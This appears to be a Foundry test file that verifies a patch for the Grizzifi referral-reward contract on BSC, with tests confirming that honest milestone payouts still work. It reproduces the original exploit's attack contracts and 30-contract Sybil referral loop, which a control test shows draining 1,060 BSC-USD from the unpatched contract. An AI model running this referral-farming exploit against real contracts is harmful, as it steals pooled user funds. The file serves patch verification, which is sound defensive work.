// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Grizzifi (Aug 2025) Sybil milestone-reward farm.
//
// The fix (patch/fix.diff): _incrementUplineTeamCount() credits a downline to an upline's
// team only if `i < getUserReferralLevels(upline)`, i.e. only within the number of
// generations the upline's ACTIVE (non-withdrawn) stake unlocks, the same rule
// _payReferralCommissions() already applies to referral commissions. It used to check
// the upline's cumulative `totalInvested >= minInvestForMilestone` (10 USDT) for every
// one of the 30 generations walked.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-Grizzifi_exp --match-path test/Grizzifi_patch.sol -vv

interface IERC20Min {
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IGrizzifiFull {
    function harvestHoney(uint256 _planId, uint256 _amount, address _referrer) external;
    function collectRefBonus() external;
    function retrieveHoneyPot(uint256 _planId) external;
    function getUserReferralLevels(address _user) external view returns (uint256);
    // users(address) is the public getter of the User struct; its 13 value-type fields are
    // read word by word in GrizzifiPatchTest._milestone() (decoding all 13 at once is stack-too-deep).
}

address constant GRIZZIFI_ADDR = 0x21ab8943380B752306aBF4D49C203B011A89266B;
address constant BSC_USD_ADDR = 0x55d398326f99059fF775485246999027B3197955;
IGrizzifiFull constant G = IGrizzifiFull(GRIZZIFI_ADDR);
IERC20Min constant USD = IERC20Min(BSC_USD_ADDR);

/// AttackContract1 / AttackContract2 from test/Grizzifi_exp.sol (renamed so both files compile together).
contract PatchAttackContract1 {
    function init(address owner, address regCenter) public {
        USD.approve(owner, type(uint256).max);
        IGrizzifiFull(owner).harvestHoney(0, 10 ether, regCenter);
        PatchAttackContract2 ac2 = new PatchAttackContract2();
        USD.transfer(address(ac2), 10 ether);
        ac2.run(BSC_USD_ADDR, owner, regCenter);
    }

    function withdraw(address token) public {
        IGrizzifiFull(token).collectRefBonus();
        USD.transfer(msg.sender, USD.balanceOf(address(this)));
    }
}

contract PatchAttackContract2 {
    function run(address token, address router0, address router1) public {
        IERC20Min(token).approve(router0, type(uint256).max);
        IGrizzifiFull(router0).harvestHoney(0, 10 ether, router1);
    }
}

contract GrizzifiPatchTest is Test {
    uint256 constant SEED = 600 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0x21ab8943380b752306abf4d49c203b011a89266b.hex";
    address[] public attackContracts = new address[](30);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 57478534 - 1);
        vm.label(GRIZZIFI_ADDR, "Grizzifi");
        vm.label(BSC_USD_ADDR, "BSC-USD");
        // The test contract is the attacker, as in test/Grizzifi_exp.sol (the attack needs ~75M
        // gas; an extra call level would withhold 1/64 of it and run out). The fork state
        // already has code at this contract's first CREATE addresses (the original test hits
        // CreateCollision there), so the helper contracts are created from a fresh nonce.
        vm.setNonce(address(this), 1_000_000);
        deal(BSC_USD_ADDR, address(this), SEED);
    }

    function _applyPatch() internal {
        vm.etch(GRIZZIFI_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// testExploit()'s three loops from test/Grizzifi_exp.sol, verbatim.
    function _attack() internal returns (uint256 poolBefore) {
        poolBefore = USD.balanceOf(GRIZZIFI_ADDR);
        for (uint256 i = 0; i < 30; i++) {
            PatchAttackContract1 ac1 = new PatchAttackContract1();
            attackContracts[i] = address(ac1);
            USD.transfer(address(ac1), 20 ether);
        }
        address regCenter = address(0);
        for (uint256 i = 0; i < 30; i++) {
            address ac1 = attackContracts[i];
            PatchAttackContract1(ac1).init(GRIZZIFI_ADDR, regCenter);
            regCenter = ac1;
        }
        for (uint256 i = 0; i < 30; i++) {
            try PatchAttackContract1(attackContracts[i]).withdraw(GRIZZIFI_ADDR) {} catch {}
        }
    }

    /// users(u) fields: 7 milestoneReward, 9 teamsCount, 10 directCount, 12 totalMilestoneEarned.
    function _milestone(address u) internal view returns (uint256 reward, uint256 team, uint256 directs, uint256 earned) {
        (bool ok, bytes memory ret) = GRIZZIFI_ADDR.staticcall(abi.encodeWithSignature("users(address)", u));
        require(ok && ret.length == 13 * 32, "users() getter");
        reward = _word(ret, 7);
        team = _word(ret, 9);
        directs = _word(ret, 10);
        earned = _word(ret, 12);
    }

    function _word(bytes memory data, uint256 i) internal pure returns (uint256 w) {
        assembly {
            w := mload(add(data, add(32, mul(i, 32))))
        }
    }

    function _deposit(address who, uint256 amount, address referrer) internal {
        deal(BSC_USD_ADDR, who, amount);
        vm.startPrank(who);
        USD.approve(GRIZZIFI_ADDR, amount);
        G.harvestHoney(0, amount, referrer);
        vm.stopPrank();
    }

    /// Control: the unpatched contract pays the farmed milestone rewards (same attack, same block).
    function test_vulnerable_milestoneRewardsFarmed() public {
        uint256 poolBefore = _attack();
        uint256 poolAfter = USD.balanceOf(GRIZZIFI_ADDR);
        (, uint256 rootTeam,, uint256 rootEarned) = _milestone(attackContracts[0]);
        emit log_named_decimal_uint("vulnerable: attacker BSC-USD", USD.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: Grizzifi net outflow", poolBefore - poolAfter, 18);
        emit log_named_uint("vulnerable: ac[0] teamsCount", rootTeam);
        emit log_named_decimal_uint("vulnerable: ac[0] milestone rewards", rootEarned, 18);
        assertEq(USD.balanceOf(address(this)), 1600 ether, "600 -> 1600 BSC-USD");
        assertEq(poolBefore - poolAfter, 1060 ether, "pool pays 1600 and keeps only 540 of stakes");
    }

    /// The patched contract: the same chain earns no milestone and the pool pays nothing out.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = _attack();
        uint256 poolAfter = USD.balanceOf(GRIZZIFI_ADDR);
        emit log_named_decimal_uint("patched: attacker BSC-USD", USD.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: Grizzifi balance before", poolBefore, 18);
        emit log_named_decimal_uint("patched: Grizzifi balance after", poolAfter, 18);

        uint256 maxTeam;
        uint256 totalMilestones;
        for (uint256 i = 0; i < 30; i++) {
            (uint256 reward, uint256 team,, uint256 earned) = _milestone(attackContracts[i]);
            assertEq(reward, 0, "no milestone reward left to claim");
            if (team > maxTeam) maxTeam = team;
            totalMilestones += earned;
        }
        emit log_named_uint("patched: largest teamsCount in the chain", maxTeam);
        assertEq(maxTeam, 2, "a 10-USDT node only counts its 2 direct referrals");
        assertEq(totalMilestones, 0, "no milestone ever credited");
        assertEq(USD.balanceOf(address(this)), 0, "attacker gets nothing back");
        // 60 deposits of 10 USDT, 10% fee to the owner: the pool gains 540 and pays nothing.
        assertEq(poolAfter, poolBefore + 540 ether, "pool keeps the stakes, pays no bonus");
    }

    /// The patch keeps team milestones for an upline whose active stake reaches the team's depth.
    function test_patched_honestTeamMilestoneStillPaid() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _deposit(alice, 1000 ether, address(0));
        assertEq(G.getUserReferralLevels(alice), 17, "1000 USDT active unlocks 17 generations");

        // Two direct recruits, then 18 second-generation members under the first one.
        address bob = makeAddr("bob");
        _deposit(bob, 10 ether, alice);
        _deposit(makeAddr("carol"), 10 ether, alice);
        for (uint256 i = 0; i < 18; i++) {
            _deposit(makeAddr(string(abi.encodePacked("member", vm.toString(i)))), 10 ether, bob);
        }

        (uint256 reward, uint256 team, uint256 directs,) = _milestone(alice);
        assertEq(team, 20, "all 20 downline members count for alice");
        assertEq(directs, 2);
        assertEq(reward, 50 ether, "first milestone (20 members) credited");
        (, uint256 bobTeam,,) = _milestone(bob);
        assertEq(bobTeam, 18, "bob's 10 USDT still counts his own direct referrals");

        uint256 before = USD.balanceOf(alice);
        vm.prank(alice);
        G.collectRefBonus();
        assertEq(USD.balanceOf(alice) - before, 50 ether, "alice collects the 50 USDT milestone");
    }

    /// The post-mortem's point: withdrawn capital no longer qualifies an upline.
    function test_patched_withdrawnStakeNoLongerCounts() public {
        _applyPatch();
        address dave = makeAddr("dave");
        _deposit(dave, 10 ether, address(0));
        vm.warp(block.timestamp + 8 days); // past plan 0's 7-day lock
        vm.prank(dave);
        G.retrieveHoneyPot(0);
        assertEq(G.getUserReferralLevels(dave), 0, "no active stake left");

        _deposit(makeAddr("erin"), 10 ether, dave);
        (, uint256 team, uint256 directs,) = _milestone(dave);
        assertEq(team, 0, "a downline does not count for a fully withdrawn upline");
        assertEq(directs, 0);
    }
}
